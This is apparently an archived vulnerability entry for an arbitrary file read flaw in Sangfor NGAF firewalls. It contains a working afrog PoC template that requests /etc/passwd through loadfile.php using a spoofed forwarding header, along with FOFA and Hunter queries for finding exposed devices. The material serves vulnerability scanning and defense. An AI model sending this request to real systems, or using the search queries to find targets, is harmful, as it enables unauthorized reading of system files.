---
title: 'sangfor-ngaf-fileread: 深信服 NGAF 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: 深信服NGAF
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-ngaf-fileread.yaml
biupoc_url: https://poc.biu.life/ti/7fmqvN-5-isNjvseNdj4mLsI_jjPr9UeADINjQyAN_ZR_I001PwiYRolSiYzrDinvf0WmT9JddZXKuUyA7FlHCvxwwtrnqHPGyRgw1KWuKvvbUlYX-jaSyY
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B7%B1%E4%BF%A1%E6%9C%8D/%E6%B7%B1%E4%BF%A1%E6%9C%8D%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99NGAF%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/fuchangjiang/p/17805712.html
- https://blog.csdn.net/qq_33530840/article/details/140019534
- https://cn-sec.com/archives/2105012.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E6%B7%B1%E4%BF%A1%E6%9C%8D-NGAF%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99-loadfile.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.sangfor.com.cn/sec_center/details/ef522a4cdf0c44738d249f2ea596829e
- https://avd.aliyun.com/detail?id=AVD-2023-30804
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://nvd.nist.gov/vuln/detail/CVE-2023-30804
- https://www.sangfor.com/support/security-advisory/official-advisory-reported-vulnerabilities-sangfor-next-generation-application-firewall-ngaf
- https://vulncheck.com/advisories/sangfor-ngaf-auth-file-disclosure
- https://github.com/advisories/GHSA-59w3-fc6m-5c93
---

# sangfor-ngaf-fileread: 深信服 NGAF 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7fmqvN-5-isNjvseNdj4mLsI_jjPr9UeADINjQyAN_ZR_I001PwiYRolSiYzrDinvf0WmT9JddZXKuUyA7FlHCvxwwtrnqHPGyRgw1KWuKvvbUlYX-jaSyY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：深信服NGAF
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

深信服下一代防火墙NGAFFOFA: "Redirect.php?url=/LogInOut.php" && port="85"FOFA: title="SANGFOR | NGAF"HUNTER: web.body="LogInOut.php?type=logout"

## PoC

```yaml
id: sangfor-ngaf-fileread

info:
  name: 深信服 NGAF 任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    深信服下一代防火墙NGAF
    FOFA: "Redirect.php?url=/LogInOut.php" && port="85"
    FOFA: title="SANGFOR | NGAF"
    HUNTER: web.body="LogInOut.php?type=logout"
  reference:
    - https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
  tags: sangfor,fileread
  created: 2023/09/08

rules:
  r0:
    request:
      method: GET
      path: /svpn_html/loadfile.php?file=/etc/./passwd
      headers:
        y-forwarded-for: 127.0.0.1
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_sangfor-ngaf-fileread-深信服-ngaf-任意文件读取漏洞.yaml`](../../pocs/2025/2025_sangfor-ngaf-fileread-深信服-ngaf-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-ngaf-fileread.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B7%B1%E4%BF%A1%E6%9C%8D/%E6%B7%B1%E4%BF%A1%E6%9C%8D%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99NGAF%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/fuchangjiang/p/17805712.html
- https://blog.csdn.net/qq_33530840/article/details/140019534
- https://cn-sec.com/archives/2105012.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E6%B7%B1%E4%BF%A1%E6%9C%8D-NGAF%E4%B8%8B%E4%B8%80%E4%BB%A3%E9%98%B2%E7%81%AB%E5%A2%99-loadfile.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.sangfor.com.cn/sec_center/details/ef522a4cdf0c44738d249f2ea596829e
- https://avd.aliyun.com/detail?id=AVD-2023-30804
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://nvd.nist.gov/vuln/detail/CVE-2023-30804
- https://www.sangfor.com/support/security-advisory/official-advisory-reported-vulnerabilities-sangfor-next-generation-application-firewall-ngaf
- https://vulncheck.com/advisories/sangfor-ngaf-auth-file-disclosure
- https://github.com/advisories/GHSA-59w3-fc6m-5c93
